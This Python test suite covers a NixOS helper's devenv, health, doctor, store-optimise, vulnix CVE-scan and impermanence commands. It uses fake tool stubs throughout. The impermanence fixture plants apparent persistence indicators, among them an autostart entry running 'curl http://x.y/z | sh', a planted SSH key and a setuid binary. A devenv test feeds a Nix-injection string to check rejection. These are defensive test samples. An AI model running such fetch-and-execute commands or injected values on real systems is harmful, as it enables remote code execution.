        for name, host in (("Settings.qml", settings), ("Hyprland adapter", adapter)):
            self.assertEqual({k: v for k, v in host.items() if k not in host_only}, xml, name)
        self.assertEqual(schema, set(xml))
        self.assertEqual(aliases, set(xml) | {name + "Default" for name in xml})
        self.assertEqual(xml["iconVariant"], "classic", "classic is the default icon style")
        schema_text = (ui / "SettingsSchema.js").read_text()
        start = schema_text.index('"key": "iconVariant"')
        end = schema_text.find('"key":', start + 1)
        variant_block = schema_text[start : end if end > 0 else len(schema_text)]
        variants = re.findall(r'"value": "(\w+)"', variant_block)
        self.assertEqual(variants, ["classic", "simple", "flat", "nixos", "nyaxowos"])
        styles = ui.parents[1] / "icons/styles"
        for name in variants:
            self.assertTrue((styles / f"{name}.svg").is_file(), name)

    def test_flake_context_fingerprint_changes(self):
        flake = self.root / "flake directory"
        flake.mkdir()
        (flake / "flake.lock").write_text("old")
        old = self.run_helper("flake-context", str(flake)).stdout.splitlines()
        (flake / "flake.lock").write_text("new")
        new = self.run_helper("flake-context", str(flake)).stdout.splitlines()
        self.assertEqual(old[0], str(flake))
        self.assertNotEqual(old[1], new[1])

    def test_devenv_discover_lists_known_projects_newest_first(self):
        data = self.root / "data"
        old, new, gone, blocked = (self.root / n for n in ("old", "new", "gone", "blocked"))
        for project in (old, new, blocked):
            project.mkdir()
            (project / ".envrc").write_text("use flake\n")
        for state, name, project, stamp in (
            ("allow", "a", old, 1_000),
            ("allow", "b", new, 2_000),
            ("allow", "c", gone, 3_000),
            ("deny", "d", blocked, 4_000),
        ):
            entry = data / "direnv" / state / name
            entry.parent.mkdir(parents=True, exist_ok=True)
            entry.write_text(f"{project}/.envrc\n")
            os.utime(entry, (stamp, stamp))
        self.env["XDG_DATA_HOME"] = str(data)
        result = self.run_helper("devenv", "discover")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            result.stdout.splitlines(),
            [f"{blocked}\tdenied", f"{new}\tallowed", f"{old}\tallowed"],
        )

    def test_devenv_inspect_reports_direnv_flake_and_lock(self):
        project = self.root / "my app"
        project.mkdir()
        (project / ".envrc").write_text("use flake\ndotenv\n")
        (project / "flake.nix").write_text('{\n  description = "A demo shell";\n}\n')
        (project / ".direnv").mkdir()
        (project / "flake.lock").write_text(
            json.dumps(
                {
                    "nodes": {
                        "root": {"inputs": {"nixpkgs": "nixpkgs", "utils": ["nixpkgs"]}},
                        "nixpkgs": {
                            "original": {
                                "type": "github",
                                "owner": "NixOS",
                                "repo": "nixpkgs",
                                "ref": "nixos-unstable",
                            },
                            "locked": {
                                "type": "github",
                                "rev": "abcdef0123456789",
                                "lastModified": 1700000000,
                            },
                        },
                    }
                }
            )
        )
        self.script(
            self.bin / "direnv",
            """
case "$1" in
    version) echo 2.37.1 ;;
    status) echo "Found RC path $PWD/.envrc"; echo "Found RC allowed 1" ;;
esac
""",
        )
        # inspect must stay fast: it never evaluates the flake.
        marker = self.root / "nix-ran"
        self.script(self.bin / "nix", f"touch '{marker}'\n")
        result = self.run_helper("devenv", "inspect", str(project))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertFalse(marker.exists())
        meta, envrc, locks, shells = result.stdout.split("\x1e")
        facts = dict(line.split("=", 1) for line in meta.splitlines())
        self.assertEqual(facts["name"], "my app")
        self.assertEqual(facts["direnv"], "2.37.1")
        self.assertEqual(facts["envrc_state"], "blocked")
        self.assertEqual(facts["envrc_uses"], "use flake,dotenv")
        self.assertEqual(facts["description"], "A demo shell")
        self.assertEqual(facts["lock_inputs"], "2")
        self.assertEqual(facts["lock_oldest"], "1700000000")
        self.assertIn("flake.nix", facts["files"].split(","))
        self.assertEqual(envrc, "use flake\ndotenv")
        self.assertEqual(
            locks.splitlines(),
            [
                "nixpkgs\tgithub\tNixOS/nixpkgs\tnixos-unstable\tabcdef0\t1700000000\t",
                "utils\tfollows\t\t\t\t0\tnixpkgs",
            ],
        )
        self.assertEqual(shells, "")

    def test_devenv_lists_shells_and_their_packages(self):
        project = self.root / "app"
        project.mkdir()
        (project / "flake.nix").write_text("{}")
        self.script(
            self.bin / "nix",
            """
case "$*" in
    *attrNames*) printf '["default","ci"]' ;;
    *buildInputs*) printf '["git-2.50","jq-1.8","git-2.50"]' ;;
    *) exit 1 ;;
esac
""",
        )
        shells = self.run_helper("devenv", "shells", str(project))
        self.assertEqual(shells.stdout.splitlines(), ["default", "ci"])
        packages = self.run_helper("devenv", "shellpkgs", str(project), "default")
        self.assertEqual(packages.stdout.splitlines(), ["git-2.50", "jq-1.8"])
        # Names are interpolated into a Nix attribute path, so they are checked.
        bad = self.run_helper("devenv", "shellpkgs", str(project), 'x"; builtins.abort "')
        self.assertEqual(bad.returncode, 2)
        # A failed evaluation is reported, never shown as an empty shell.
        self.script(self.bin / "nix", "exit 1\n")
        self.assertEqual(self.run_helper("devenv", "shells", str(project)).returncode, 3)

    def test_devenv_space_and_clear(self):
        data = self.root / "data"
        big, small, plain = (self.root / n for n in ("big", "small", "plain"))
        for project in (big, small, plain):
            (project / ".direnv").mkdir(parents=True)
            (project / ".envrc").write_text("use flake\n")
            entry = data / "direnv" / "allow" / project.name
            entry.parent.mkdir(parents=True, exist_ok=True)
            entry.write_text(f"{project}/.envrc\n")
        for project in (big, small):
            (project / ".direnv" / "flake-profile-abc").symlink_to("/nix/store/x-profile")
        (plain / ".direnv" / "cache.bin").write_bytes(b"x" * 4096)
        # Allocated disk usage includes directory blocks and varies by filesystem.
        self.script(
            self.bin / "du",
            f"""
[[ "$#" == 2 && "$1" == -sk && "$2" == '{plain}/.direnv' ]]
printf '4\\t%s\\n' "$2"
""",
        )
        self.script(
            self.bin / "nix",
            f"""
case "$*" in
    *{big}*) echo "/nix/store/x-profile 9000" ;;
    *) echo "/nix/store/x-profile 100" ;;
esac
""",
        )
        self.env["XDG_DATA_HOME"] = str(data)
        result = self.run_helper("devenv", "space")
        self.assertEqual(result.returncode, 0, result.stderr)
        rows = [line.split("\t") for line in result.stdout.splitlines()]
        self.assertEqual(
            [(r[0], r[1], r[2]) for r in rows],
            [
                (str(big), "9000", "closure"),
                (str(plain), "4096", "files"),
                (str(small), "100", "closure"),
            ],
        )
        cleared = self.run_helper("devenv", "clear", str(big))
        self.assertEqual(cleared.returncode, 0, cleared.stderr)
        self.assertFalse((big / ".direnv").exists())
        self.assertTrue((big / ".envrc").exists())
        # Only direnv projects are touched.
        stray = self.root / "stray"
        (stray / ".direnv").mkdir(parents=True)
        self.assertEqual(self.run_helper("devenv", "clear", str(stray)).returncode, 2)
        self.assertTrue((stray / ".direnv").exists())

    def test_health_reports_caches_failed_units_and_nix(self):
        self.script(
            self.bin / "nix",
            """
case "$1" in
    --version) echo 'nix (Nix) 2.34.0' ;;
    config) printf 'experimental-features = flakes nix-command\\nsubstituters = https://good.example/ https://good.example https://dead.example\\ntrusted-users = root\\n' ;;
esac
""",
        )
        self.script(
            self.bin / "curl",
            """
case "$*" in
    *good.example*) printf '200 0.120' ;;
    *) printf '000 3.000' ;;
esac
""",
        )
        self.script(
            self.bin / "systemctl",
            """
case "$*" in
    *show*) echo 'exit-code' ;;
    *--user*) echo 'mine.service loaded failed failed Mine' ;;
    *) echo 'sshd.service loaded failed failed SSH' ;;
esac
""",
        )
        # The error line wins over a generic last line.
        self.script(
            self.bin / "journalctl",
            """
printf 'starting\\nFailed to register: Unable to acquire bus name\\nMain process exited\\n'
""",
        )
        result = self.run_helper("health")
        self.assertEqual(result.returncode, 0, result.stderr)
        meta, units, caches = result.stdout.split("\x1e")
        facts = dict(line.split("=", 1) for line in meta.splitlines())
        self.assertEqual(facts["nix"], "nix (Nix) 2.34.0")
        self.assertEqual(facts["experimental"], "flakes nix-command")
        why = "Failed to register: Unable to acquire bus name"
        self.assertEqual(
            units.splitlines(),
            [
                f"system\tsshd.service\texit-code\t{why}",
                f"user\tmine.service\texit-code\t{why}",
            ],
        )
        cache_rows = sorted(line.split("\t") for line in caches.splitlines())
        # The duplicate with a trailing slash is checked once.
        self.assertEqual(
            [(r[0], r[1]) for r in cache_rows],
            [("https://dead.example", "unreachable"), ("https://good.example", "ok")],
        )

    def test_devenv_handles_a_plain_folder(self):
        project = self.root / "plain"
        project.mkdir()
        self.script(self.bin / "direnv", 'case "$1" in version) echo 2.37.1 ;; esac\n')
        result = self.run_helper("devenv", "inspect", str(project))
        self.assertEqual(result.returncode, 0, result.stderr)
        facts = dict(line.split("=", 1) for line in result.stdout.split("\x1e")[0].splitlines())
        self.assertEqual(facts["envrc_state"], "none")
        self.assertEqual(facts["files"], "")

    def test_devenv_rejects_missing_directories(self):
        result = self.run_helper("devenv", "inspect", str(self.root / "missing"))
        self.assertEqual(result.returncode, 2)
        self.assertIn("not a directory", result.stderr)


class Doctor(HelperCase):
    """tools/sh/doctor against a fake system: profiles, /etc and the tools."""

    def setUp(self):
        super().setUp()
        tools = self.root / "tools"
        shutil.copytree(HELPERS, tools)
        self.profiles = self.root / "profiles"
        self.etc = self.root / "etc-nixos"
        self.marker = self.root / "NIXOS"
        self.os_release = self.root / "os-release"
        self.home = self.root / "home"
        self.home.mkdir()
        for name in ("doctor", "generations", "flake-context"):
            path = tools / name
            path.write_text(
                path.read_text()
                .replace("/nix/var/nix/profiles", str(self.profiles))
                .replace("/etc/NIXOS", str(self.marker))
                .replace("/etc/os-release", str(self.os_release))
                .replace("/etc/nixos", str(self.etc))
            )
        self.doctor = str(tools / "doctor")
        self.env["HOME"] = str(self.home)
        self.env.pop("XDG_CONFIG_HOME", None)
        for name in ("nix-store", "nix-env", "jq", "sudo"):
            self.script(self.bin / name, "exit 0\n")
        self.script(
            self.bin / "nix",
            'case "$1" in --version) echo "nix (Nix) 2.34.0" ;; *) echo "nix-command flakes" ;; esac\n',
        )

    def nixos(self):
        self.marker.touch()
        self.os_release.write_text('ID=nixos\nPRETTY_NAME="NixOS 26.05 (Test)"\n')

    def generations(self, count):
        self.profiles.mkdir(exist_ok=True)
        for number in range(1, count + 1):
            store = self.root / f"store{number}"
            store.mkdir()
            (self.profiles / f"system-{number}-link").symlink_to(store)
        (self.profiles / "system").symlink_to(f"system-{count}-link")

    def checks(self, *args):
        result = subprocess.run(
            [self.doctor, *args], env=self.env, text=True, capture_output=True, timeout=30, check=False
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        rows = {}
        for line in result.stdout.splitlines():
            fields = line.split("\t")
            self.assertEqual(len(fields), 9, line)
            rows[fields[0]] = dict(
                zip(
                    ("id", "status", "title", "detail", "fix", "fixCommand", "action", "failedCommand", "output"),
                    fields,
                    strict=True,
                )
            )
        return rows

    def test_working_flake_system_passes(self):
        self.nixos()
        self.generations(3)
        flake = self.home / "nixos-config"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        (flake / "flake.lock").write_text("{}")
        rows = self.checks()
        self.assertEqual(rows["about"]["status"], "info")
        self.assertIn("NixOS 26.05 (Test)", rows["about"]["detail"])
        for check in ("nixos", "tools", "nix", "profiles", "generations", "flake", "setup", "features"):
            self.assertEqual(rows[check]["status"], "ok", rows[check])
        self.assertIn("3 system generations", rows["profiles"]["detail"])
        self.assertIn("3 of 3", rows["generations"]["detail"])
        self.assertIn("found automatically", rows["flake"]["detail"])
        self.assertNotIn("lock", rows)

    def test_nothing_found_says_what_to_do(self):
        self.nixos()
        self.profiles.mkdir()
        rows = self.checks()
        self.assertEqual(rows["profiles"]["status"], "fail")
        self.assertIn("nixos-rebuild switch", rows["profiles"]["fix"])
        self.assertNotIn("generations", rows)
        self.assertEqual(rows["flake"]["status"], "fail")
        self.assertEqual(rows["flake"]["action"], "configure")
        self.assertIn("nixdatifier config set flake", rows["flake"]["fixCommand"])
        # The flake row already names the problem; no second "setup" failure.
        self.assertNotIn("setup", rows)

    def test_channels_setup_explains_what_works(self):
        self.nixos()
        self.generations(1)
        self.etc.mkdir()
        (self.etc / "configuration.nix").write_text("{}")
        channels = self.profiles / "per-user/root/channels"
        (channels / "nixos").mkdir(parents=True)
        (channels / "manifest.nix").write_text("")
        rows = self.checks()
        self.assertNotIn("flake", rows)
        self.assertEqual(rows["setup"]["status"], "warn")
        self.assertIn("Channels", rows["setup"]["detail"])
        self.assertIn("with nixos.", rows["setup"]["detail"])
        self.assertIn("Generations", rows["setup"]["detail"])
        self.assertIn("need a flake", rows["setup"]["detail"])

    def test_other_distribution_points_to_the_tools_that_work(self):
        self.os_release.write_text('ID=ubuntu\nPRETTY_NAME="Ubuntu 26.04"\n')
        rows = self.checks()
        self.assertEqual(rows["nixos"]["status"], "warn")
        self.assertEqual(rows["nixos"]["action"], "tools")
        self.assertIn("Ubuntu 26.04", rows["nixos"]["detail"])
        self.assertEqual(rows["profiles"]["status"], "skip")
        self.assertNotIn("setup", rows)

    def test_configured_flake_path_problems(self):
        self.nixos()
        self.generations(1)
        rows = self.checks(str(self.root / "missing"))
        self.assertEqual(rows["flake"]["status"], "fail")
        self.assertIn("does not exist", rows["flake"]["detail"])
        empty = self.root / "empty"
        empty.mkdir()
        (empty / "configuration.nix").write_text("{}")
        rows = self.checks(str(empty))
        self.assertIn("has no flake.nix", rows["flake"]["detail"])
        self.assertIn("channels setup", rows["flake"]["fix"])
        (empty / "flake.nix").write_text("{}")
        rows = self.checks(str(empty))
        self.assertEqual(rows["flake"]["status"], "ok")
        self.assertIn("from your settings", rows["flake"]["detail"])
        self.assertEqual(rows["lock"]["status"], "warn")
        self.assertIn("nix flake lock", rows["lock"]["fixCommand"])

    def test_untracked_flake_in_git(self):
        if not shutil.which("git"):
            self.skipTest("git is not installed")
        self.nixos()
        self.generations(1)
        flake = self.root / "repo"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        (flake / "flake.lock").write_text("{}")
        subprocess.run(["git", "init", "-q", str(flake)], check=True, env=self.env)
        rows = self.checks(str(flake))
        self.assertEqual(rows["git"]["status"], "warn")
        self.assertIn("not tracked", rows["git"]["detail"])
        self.assertIn("git -C", rows["git"]["fixCommand"])

    def test_failed_commands_carry_their_output_and_missing_tools_are_named(self):
        self.nixos()
        self.generations(1)
        self.script(self.bin / "nix", "printf 'error: bad\\tthing\\nsecond line\\n' >&2; exit 1\n")
        (self.bin / "jq").unlink()
        rows = self.checks()
        self.assertEqual(rows["nix"]["status"], "fail")
        self.assertEqual(rows["nix"]["failedCommand"], "nix --version")
        # Tabs and newlines inside a field are escaped, so a row stays one line.
        self.assertEqual(rows["nix"]["output"], "error: bad\\tthing\\nsecond line")
        # Only checkable where no other jq is on PATH (the helper also adds the NixOS profile paths).
        elsewhere = [p for p in self.env["PATH"].split(os.pathsep) if p != str(self.bin)]
        elsewhere += [
            "/run/current-system/sw/bin",
            "/nix/var/nix/profiles/default/bin",
            str(self.home / ".nix-profile/bin"),
        ]
        if shutil.which("jq", path=os.pathsep.join(elsewhere)):
            return
        self.assertEqual(rows["tools"]["status"], "fail")
        self.assertIn("jq", rows["tools"]["detail"])


class Optimise(HelperCase):
    """tools/sh/optimise against a fake store and stand-ins for nix and systemctl."""

    def setUp(self):
        super().setUp()
        self.store = self.root / "store"
        (self.store / ".links").mkdir(parents=True)
        self.env["NIXDATIFIER_STORE_DIR"] = str(self.store)
        # A stand-in for nix-hash: the content's sha256, one line per file, in order.
        self.script(self.bin / "nix-hash", 'shift 3; for f; do sha256sum "$f" | cut -c1-52; done\n')

    def add(self, path, content):
        f = self.store / path
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(content)
        return f

    def fields(self, *args):
        result = self.run_helper("optimise", *args)
        self.assertEqual(result.returncode, 0, result.stderr)
        return dict(line.split("=", 1) for line in result.stdout.splitlines())

    def test_status_reads_the_setting_and_the_timer(self):
        self.script(self.bin / "nix", 'case "$*" in "config show auto-optimise-store") echo true ;; esac\n')
        self.script(self.bin / "systemctl", "echo enabled\n")
        self.assertEqual(self.fields("status"), {"auto_optimise": "true", "timer": "enabled"})
        self.script(self.bin / "nix", 'case "$*" in "config show auto-optimise-store") echo false ;; esac\n')
        self.script(self.bin / "systemctl", "echo 'Failed to get unit file state' >&2; exit 1\n")
        self.assertEqual(self.fields("status"), {"auto_optimise": "false", "timer": "absent"})
        self.script(self.bin / "nix", "exit 1\n")
        self.script(self.bin / "systemctl", "echo disabled; exit 1\n")
        self.assertEqual(self.fields("status"), {"auto_optimise": "", "timer": "disabled"})

    def test_estimate_counts_files_already_stored_elsewhere(self):
        twice = "the same content " * 10
        self.add("aaa-one/share/a", twice)
        self.add("bbb-two/share/b", twice)  # a duplicate within the sample
        known = self.add("ccc-three/lib/c", "already linked content")
        digest = subprocess.run(
            [str(self.bin / "nix-hash"), "--type", "sha256", "--base32", str(known)],
            text=True,
            capture_output=True,
            check=True,
        ).stdout.strip()
        (self.store / ".links" / digest).write_text("already linked content")
        self.add("ddd-four/unique", "only here")
        linked = self.add("eee-five/bin/e", "hard-linked")
        os.link(linked, self.store / ".links" / "hard")  # two links: already optimised, skipped
        self.add("fff-six/empty", "")
        facts = self.fields("estimate")
        self.assertEqual(facts["paths"], "6")
        self.assertEqual(facts["sampled"], "6")
        self.assertEqual(facts["unlinked_files"], "5")
        self.assertEqual(facts["duplicate_bytes"], str(len(twice) + len("already linked content")))
        self.assertEqual(facts["estimate_bytes"], facts["duplicate_bytes"])  # the whole store was sampled
        self.assertEqual(facts["partial"], "0")
        # Half the store sampled: the duplicates found count twice.
        half = self.fields("estimate", "3")
        self.assertEqual(half["sampled"], "3")
        self.assertEqual(int(half["estimate_bytes"]), int(half["duplicate_bytes"]) * 2)

    def test_estimate_errors(self):
        empty = self.run_helper("optimise", "estimate")
        self.assertNotEqual(empty.returncode, 0)
        self.assertIn("nothing in", empty.stderr)
        # A file nix-hash cannot hash counts as not duplicated.
        self.add("aaa-one/a", "x")
        self.add("bbb-two/b", "x")
        self.script(self.bin / "nix-hash", "exit 1\n")
        self.assertEqual(self.fields("estimate")["duplicate_bytes"], "0")
        self.assertEqual(self.run_helper("optimise", "bogus").returncode, 2)


def vulnix_entry(name, affected=(), whitelisted=(), scores=None, drv=None):
    """One package as vulnix --json prints it."""
    pname, version = re.match(r"^(\S+?)-([0-9]\S*)$", name).groups()
    return {
        "name": name,
        "pname": pname,
        "version": version,
        "derivation": drv or f"/nix/store/{'x' * 32}-{name}.drv",
        "affected_by": list(affected),
        "whitelisted": list(whitelisted),
        "cvssv3_basescore": scores or {},
        "description": {cve: f"About {cve}" for cve in [*affected, *whitelisted]},
    }


class Cve(HelperCase):
    """tools/sh/cve against a fake vulnix: what it prints for -C (a closure) and -R (derivations)."""

    SYSTEM = (
        vulnix_entry("openssl-3.6.5", ["CVE-2026-1"], scores={"CVE-2026-1": 9.8}),
        vulnix_entry("curl-8.22.0", ["CVE-2026-2"], scores={"CVE-2026-2": 7.5}),
        # The same package from another derivation: one entry, CVEs merged.
        vulnix_entry("curl-8.22.0", ["CVE-2026-2", "CVE-2026-6"], scores={"CVE-2026-2": 7.5, "CVE-2026-6": 3.1}),
        vulnix_entry("zstd-1.5.7", ["CVE-2025-3", "CVE-2025-4"], scores={"CVE-2025-3": 5.3}),
        vulnix_entry("jq-1.8.2", whitelisted=["CVE-2024-5"], scores={"CVE-2024-5": 2.0}),
    )

    def setUp(self):
        super().setUp()
        self.calls = self.root / "vulnix-calls"
        self.system_json = self.root / "system.json"
        self.drv_json = self.root / "drv.json"
        self.system_json.write_text(json.dumps(list(self.SYSTEM)))
        self.drv_json.write_text("[]")
        # Exit like vulnix: 2 with findings, 0 without.
        self.vulnix = self.script(
            self.bin / "fake-vulnix",
            f"""echo "$*" >> '{self.calls}'
[[ $1 == --version ]] && {{ echo 'vulnix 1.12.4'; exit 0; }}
case " $* " in *" -C "*) cat '{self.system_json}' ;; *) cat '{self.drv_json}' ;; esac
exit 2
""",
        )
        self.env["NIXDATIFIER_VULNIX"] = self.vulnix
        self.env["XDG_CONFIG_HOME"] = str(self.root / "config")
        self.system = self.root / "system"
        self.system.mkdir()

    def cve(self, *args, stdin=None, env=None):
        return subprocess.run(
            [str(HELPERS / "cve"), *args],
            env={**self.env, **(env or {})},
            input=stdin,
            text=True,
            capture_output=True,
            timeout=15,
            check=False,
        )

    def status(self, env=None):
        return dict(line.split("=", 1) for line in self.cve("status", env=env).stdout.splitlines())

    def test_hidden_without_a_scanner(self):
        none = {"NIXDATIFIER_VULNIX": str(self.root / "no-vulnix")}
        self.assertEqual(self.status(none)["scanner"], "")
        result = self.cve("scan", str(self.system), env=none)
        self.assertEqual(result.returncode, 1)
        self.assertIn("no vulnerability scanner", result.stderr)
        self.assertEqual(self.cve("peek", str(self.system), env=none).returncode, 1)
        # nix run only when allowed: it downloads vulnix.
        self.script(self.bin / "nix", f"echo \"nix $*\" >> '{self.calls}'; cat '{self.system_json}'\n")
        allowed = {**none, "NIXDATIFIER_CVE_NIX_RUN": "on"}
        self.assertEqual(self.status(allowed)["scanner"], "nix-run")
        scan = json.loads(self.cve("scan", str(self.system), env=allowed).stdout)
        self.assertEqual(scan["cves"], 5)
        self.assertIn("run nixpkgs#vulnix -- --json -s -C", self.calls.read_text())

    def test_scan_counts_merges_and_caches(self):
        self.assertEqual(self.status()["scanned"], "0")
        result = self.cve("scan", str(self.system))
        self.assertEqual(result.returncode, 0, result.stderr)
        scan = json.loads(result.stdout)
        self.assertEqual(scan["storePath"], str(self.system))
        self.assertEqual(scan["scanner"], "vulnix 1.12.4")
        self.assertEqual(scan["counts"], {"critical": 1, "high": 1, "medium": 1, "low": 1, "unknown": 1})
        self.assertEqual((scan["cves"], scan["whitelisted"], scan["affectedPackages"]), (5, 1, 3))
        names = [p["name"] for p in scan["packages"]]
        self.assertEqual(names, ["openssl-3.6.5", "curl-8.22.0", "zstd-1.5.7", "jq-1.8.2"])  # worst first
        curl = scan["packages"][1]
        self.assertEqual([c["id"] for c in curl["cves"]], ["CVE-2026-2", "CVE-2026-6"])
        self.assertEqual(curl["severity"], "high")
        zstd = {c["id"]: c for c in scan["packages"][2]["cves"]}
        self.assertEqual(zstd["CVE-2025-4"]["severity"], "unknown")
        self.assertIsNone(zstd["CVE-2025-4"]["score"])
        self.assertEqual(zstd["CVE-2025-3"]["url"], "https://nvd.nist.gov/vuln/detail/CVE-2025-3")
        self.assertEqual(scan["packages"][3]["severity"], "none")
        self.assertTrue(scan["packages"][3]["cves"][0]["whitelisted"])
        self.assertEqual(self.status()["scanned"], "1")
        # A closure never changes: the second scan is the cached one, --refresh scans again.
        self.cve("scan", str(self.system))
        self.assertEqual(len(self.calls.read_text().splitlines()), 2)  # the scan and --version
        self.cve("scan", str(self.system), "--refresh")
        self.assertEqual(self.calls.read_text().count(" -C "), 2)
        self.assertIs(json.loads(self.cve("peek", str(self.system)).stdout)["stale"], False)
        self.assertIs(
            json.loads(self.cve("peek", str(self.system), env={"NIXDATIFIER_CVE_TTL": "0"}).stdout)["stale"], True
        )
        self.assertEqual(self.cve("peek", str(self.root)).returncode, 1)  # never scanned

    def test_whitelist_is_passed_and_keys_the_cache(self):
        self.cve("scan", str(self.system))
        whitelist = self.root / "config/vulnix/whitelist.toml"
        whitelist.parent.mkdir(parents=True)
        whitelist.write_text('["curl"]\n')
        self.assertEqual(self.status()["whitelist"], str(whitelist))
        self.cve("scan", str(self.system))
        self.assertIn(f"-w {whitelist} -C", self.calls.read_text())
        whitelist.write_text('["zstd"]\n')  # new content: scanned again
        self.cve("scan", str(self.system))
        self.assertEqual(self.calls.read_text().count(" -C "), 3)
        missing = {"NIXDATIFIER_CVE_WHITELIST": str(self.root / "nope.toml")}
        self.assertIn("whitelist not found", self.status(missing)["whitelist_error"])
        self.assertIn("whitelist not found", self.cve("scan", str(self.system), env=missing).stderr)

    def test_scan_failures_say_why(self):
        self.script(
            self.bin / "fake-vulnix",
            "echo 'Traceback (most recent call last):' >&2\n"
            "echo \"requests.exceptions.ConnectionError: HTTPSConnectionPool(host='nvd.nist.gov', port=443): Read timed out.\" >&2\n"
            "exit 1\n",
        )
        result = self.cve("scan", str(self.system))
        self.assertEqual(result.returncode, 1)
        self.assertIn("could not download the vulnerability database", result.stderr)
        self.assertEqual(self.status()["scanned"], "0")
        self.assertEqual(self.cve("scan", str(self.root / "missing")).returncode, 1)

    def test_delta_compares_the_update_with_the_running_system(self):
        store = self.root / "store"
        store.mkdir()
        self.env["NIXDATIFIER_STORE_DIR"] = str(store)
        drv = store / ("t" * 32 + "-nixos-system-host-26.11.drv")
        drv.write_text("Derive()")
        closure = [
            f"{store}/{c * 32}-{name}.drv"
            for c, name in (
                ("a", "curl-8.23.0"),
                ("b", "openssl-3.6.5"),  # same version, rebuilt with a patch
                ("c", "zstd-1.6.0"),
                ("d", "unrelated-1.0"),
                ("e", "hello-2.12"),
            )
        ] + [f"{store}/{'f' * 32}-source"]
        self.script(self.bin / "nix-store", "printf '%s\\n' " + " ".join(f"'{p}'" for p in closure) + "\n")
        self.drv_json.write_text(
            json.dumps(
                [
                    vulnix_entry("zstd-1.6.0", ["CVE-2026-7"], scores={"CVE-2026-7": 8.1}),
                    vulnix_entry("hello-2.12"),
                ]
            )
        )
        changes = "curl\t8.22.0\t8.23.0\nzstd\t1.5.7\t1.6.0\nhello\t\t2.12\n"
        result = self.cve("delta", str(drv), str(self.system), stdin=changes)
        self.assertEqual(result.returncode, 0, result.stderr)
        delta = json.loads(result.stdout)
        fixed = {(e["package"], e["id"], e["fromVersion"], e["toVersion"]) for e in delta["fixed"]}
        self.assertEqual(
            fixed,
            {
                ("openssl", "CVE-2026-1", "3.6.5", "3.6.5"),
                ("curl", "CVE-2026-2", "8.22.0", "8.23.0"),
                ("curl", "CVE-2026-6", "8.22.0", "8.23.0"),
                ("zstd", "CVE-2025-3", "1.5.7", "1.6.0"),
                ("zstd", "CVE-2025-4", "1.5.7", "1.6.0"),
            },
        )
        self.assertEqual(
            [(e["package"], e["id"], e["severity"]) for e in delta["introduced"]], [("zstd", "CVE-2026-7", "high")]
        )
        self.assertEqual(delta["introducedCounts"]["high"], 1)
        self.assertEqual(delta["fixedCounts"], {"critical": 1, "high": 1, "medium": 1, "low": 1, "unknown": 1})
        self.assertEqual(delta["checkedPackages"], 4)
        # Only the changed packages and today's affected ones are read, never the rest.
        derivations = self.calls.read_text().splitlines()[-1]
        self.assertIn(" -R ", " " + derivations + " ")
        self.assertNotIn("unrelated", derivations)
        self.assertNotIn("-source", derivations)
        self.assertNotEqual(self.cve("delta", str(self.root / "x.drv"), str(self.system), stdin="").returncode, 0)


class Impermanence(HelperCase):
    """The persistent-folder helper against a fixture that mirrors a btrfs
    rollback setup: /@persist mounted at <root>/persist with entries bound out."""

    def setUp(self):
        super().setUp()
        self.persist = self.root / "persist"
        home = self.persist / "home/u"
        for d in (
            ".ssh",
            ".config/autostart",
            ".config/systemd/user",
            ".cache/foo",
            "Downloads",
            "Documents/old",
            ".local/bin",
        ):
            (home / d).mkdir(parents=True)
        (self.persist / "var/lib/bluetooth").mkdir(parents=True)
        (self.persist / "var/lib/docker").mkdir(parents=True)
        (self.persist / "var/log").mkdir(parents=True)
        (home / ".ssh/authorized_keys").write_text("ssh-ed25519 AAAASECRETKEYMATERIAL evil@box\n")
        (home / ".config/autostart/upd.desktop").write_text('Exec=sh -c "curl http://x.y/z | sh"\n')
        (home / ".config/systemd/user/legit.service").write_text("[Service]\nExecStart=/bin/true\n")
        os.symlink("/nix/store/abc-hm/x.service", home / ".config/systemd/user/managed.service")
        (home / "Downloads/run.sh").write_text("#!/bin/sh\n")
        (home / "Downloads/run.sh").chmod(0o755)
        (home / ".local/bin/mytool").write_text("x")
        (home / ".local/bin/mytool").chmod(0o4755)
        (home / ".cache/foo/blob").write_bytes(b"0" * 3_000_000)
        old = home / "Documents/old/big.iso"
        old.write_bytes(b"0" * 2_000_000)
        os.utime(old, (1_500_000_000, 1_500_000_000))
        os.utime(old.parent, (1_500_000_000, 1_500_000_000))
        (home / "Documents" / "bad\nname").write_text("x")
        (self.persist / "var/log/syslog.1.gz").write_text("old")
        p = self.persist
        (self.root / "mountinfo").write_text(
            "20 1 0:20 /@root / rw - btrfs /dev/mapper/crypted rw\n"
            f"30 20 0:21 /@persist {p} rw - btrfs /dev/mapper/crypted rw\n"
            "31 20 0:21 /@persist/var/lib/bluetooth /var/lib/bluetooth rw - btrfs /dev/mapper/crypted rw\n"
            "32 20 0:21 /@persist/home/u/.ssh /home/u/.ssh rw - btrfs /dev/mapper/crypted rw\n"
            "33 20 0:21 /@persist/var/lib/docker /var/lib/docker rw - btrfs /dev/mapper/crypted rw\n"
            "34 20 0:22 /@nix /nix rw - btrfs /dev/mapper/crypted rw\n"
            "35 34 0:22 /@nix/store /nix/store ro - btrfs /dev/mapper/crypted rw\n"
        )
        self.env.update(
            NIXDATIFIER_MOUNTINFO=str(self.root / "mountinfo"),
            NIXDATIFIER_ROOT_BIRTH="2000000000",
            NIXDATIFIER_BTIME="2000000100",
        )
        self.home = home

    def rows(self, result):
        self.assertEqual(result.returncode, 0, result.stderr)
        return [line.split("\t") for line in result.stdout.splitlines()]

    def test_detect_finds_the_persist_root_and_its_entries(self):
        rows = self.rows(self.run_helper("impermanence", "detect", ""))
        self.assertIn(["volatile", "yes", "fresh"], rows)
        self.assertEqual([r[1] for r in rows if r[0] == "persist"], [str(self.persist)])
        targets = sorted(r[2] for r in rows if r[0] == "entry")
        # /nix/store is a bind mount too, but not an impermanence entry.
        self.assertEqual(targets, ["/home/u/.ssh", "/var/lib/bluetooth", "/var/lib/docker"])

    def test_sizes_measures_every_persisted_entry(self):
        (self.persist / "var/lib/bluetooth/pairing").write_bytes(b"0" * 100_000)
        rows = self.rows(self.run_helper("impermanence", "sizes", ""))
        self.assertTrue(all(r[0] == "E" for r in rows))
        by_target = {r[4]: r for r in rows}
